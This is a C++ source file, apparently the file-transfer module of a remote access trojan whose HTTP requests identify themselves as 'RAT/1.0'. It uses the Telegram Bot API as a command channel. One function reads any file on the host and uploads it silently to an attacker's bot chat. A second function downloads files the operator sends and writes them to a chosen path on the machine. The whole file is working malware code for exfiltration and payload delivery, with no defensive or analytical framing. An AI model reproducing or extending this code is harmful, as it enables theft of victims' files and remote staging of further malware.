#include "file_manager.h"
#include <windows.h>
#include <winhttp.h>
#include <fstream>
#include <vector>
#include <string>
#include <urlmon.h>

#pragma comment(lib, "winhttp.lib")

// Helper to safely convert wstring to string (UTF-8)
std::string WStringToString(const std::wstring& wstr) {
    if (wstr.empty()) return std::string();
    int size_needed = WideCharToMultiByte(CP_UTF8, 0, &wstr[0], (int)wstr.size(), NULL, 0, NULL, NULL);
    std::string strTo(size_needed, 0);
    WideCharToMultiByte(CP_UTF8, 0, &wstr[0], (int)wstr.size(), &strTo[0], size_needed, NULL, NULL);
    return strTo;
}

void SendTelegramDocument(const std::wstring& filepath, const std::wstring& botToken, const std::wstring& chatId) {
    // 1. Check if file exists to prevent crash
    if (GetFileAttributesW(filepath.c_str()) == INVALID_FILE_ATTRIBUTES) {
        return; // File doesn't exist, silently fail
    }

    std::ifstream file(filepath, std::ios::binary);
    if (!file.is_open()) return;

    file.seekg(0, std::ios::end);
    size_t fileSize = file.tellg();
    file.seekg(0, std::ios::beg);
    
    if (fileSize == 0 || fileSize > 50 * 1024 * 1024) { // Telegram limit 50MB
        file.close();
        return;
    }

    std::vector<char> fileData(fileSize);
    file.read(fileData.data(), fileSize);
    file.close();

    // 2. Extract filename for multipart header
    size_t lastSlash = filepath.find_last_of(L"\\/");
    std::wstring filenameW = (lastSlash != std::wstring::npos) ? filepath.substr(lastSlash + 1) : filepath;
    std::string filename = WStringToString(filenameW);

    // 3. Setup multipart/form-data
    std::string boundary = "----WebKitFormBoundary7MA4YWxkTrZu0gW";
    std::string body;
    body += "--" + boundary + "\r\n";
    body += "Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n" + WStringToString(chatId) + "\r\n";
    body += "--" + boundary + "\r\n";
    body += "Content-Disposition: form-data; name=\"document\"; filename=\"" + filename + "\"\r\n";
    body += "Content-Type: application/octet-stream\r\n\r\n";
    body.append(fileData.begin(), fileData.end());
    body += "\r\n--" + boundary + "--\r\n";

    // 4. Send via WinHTTP
    std::wstring url = L"/bot" + botToken + L"/sendDocument";
    std::wstring domain = L"api.telegram.org";

    HINTERNET hSession = WinHttpOpen(L"RAT/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    HINTERNET hConnect = WinHttpConnect(hSession, domain.c_str(), INTERNET_DEFAULT_HTTPS_PORT, 0);
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", url.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    
    std::wstring headers = L"Content-Type: multipart/form-data; boundary=" + std::wstring(boundary.begin(), boundary.end()) + L"\r\n";
    
    WinHttpSendRequest(hRequest, headers.c_str(), -1L, (LPVOID)body.data(), body.size(), body.size(), 0);
    WinHttpReceiveResponse(hRequest, NULL);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
}


//NEW UPDATE 

void DownloadTelegramFile(const std::wstring& fileId, const std::wstring& savePath, const std::wstring& botToken) {
    // 1. Prothome file_id diye getFile API call kore file path ta ber korte hobe
    std::wstring url = L"/bot" + botToken + L"/getFile?file_id=" + fileId;
    
    HINTERNET hSession = WinHttpOpen(L"RAT/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    HINTERNET hConnect = WinHttpConnect(hSession, L"api.telegram.org", INTERNET_DEFAULT_HTTPS_PORT, 0);
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", url.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    
    WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    WinHttpReceiveResponse(hRequest, NULL);

    std::string response;
    DWORD dwSize = 0;
    DWORD dwDownloaded = 0;
    do {
        dwSize = 0;
        WinHttpQueryDataAvailable(hRequest, &dwSize);
        if (dwSize == 0) break;
        char* pszOutBuffer = new char[dwSize + 1];
        ZeroMemory(pszOutBuffer, dwSize + 1);
        WinHttpReadData(hRequest, (LPVOID)pszOutBuffer, dwSize, &dwDownloaded);
        response.append(pszOutBuffer);
        delete[] pszOutBuffer;
    } while (dwSize > 0);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);

    // 2. JSON theke file_path extract koro
    size_t pos = response.find("\"file_path\":\"");
    if (pos == std::string::npos) return;
    size_t endPos = response.find("\"", pos + 13);
    std::string filePath = response.substr(pos + 13, endPos - (pos + 13));

    // 3. Real file ta download koro
    std::wstring fileUrl = L"/file/bot" + botToken + L"/" + std::wstring(filePath.begin(), filePath.end());
    
    hSession = WinHttpOpen(L"RAT/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    hConnect = WinHttpConnect(hSession, L"api.telegram.org", INTERNET_DEFAULT_HTTPS_PORT, 0);
    hRequest = WinHttpOpenRequest(hConnect, L"GET", fileUrl.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    
    WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    WinHttpReceiveResponse(hRequest, NULL);

    std::ofstream outFile(savePath, std::ios::binary);
    if (outFile.is_open()) {
        do {
            dwSize = 0;
            WinHttpQueryDataAvailable(hRequest, &dwSize);
            if (dwSize == 0) break;
            char* pszOutBuffer = new char[dwSize + 1];
            ZeroMemory(pszOutBuffer, dwSize + 1);
            WinHttpReadData(hRequest, (LPVOID)pszOutBuffer, dwSize, &dwDownloaded);
            outFile.write(pszOutBuffer, dwDownloaded);
            delete[] pszOutBuffer;
        } while (dwSize > 0);
        outFile.close();
    }

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
}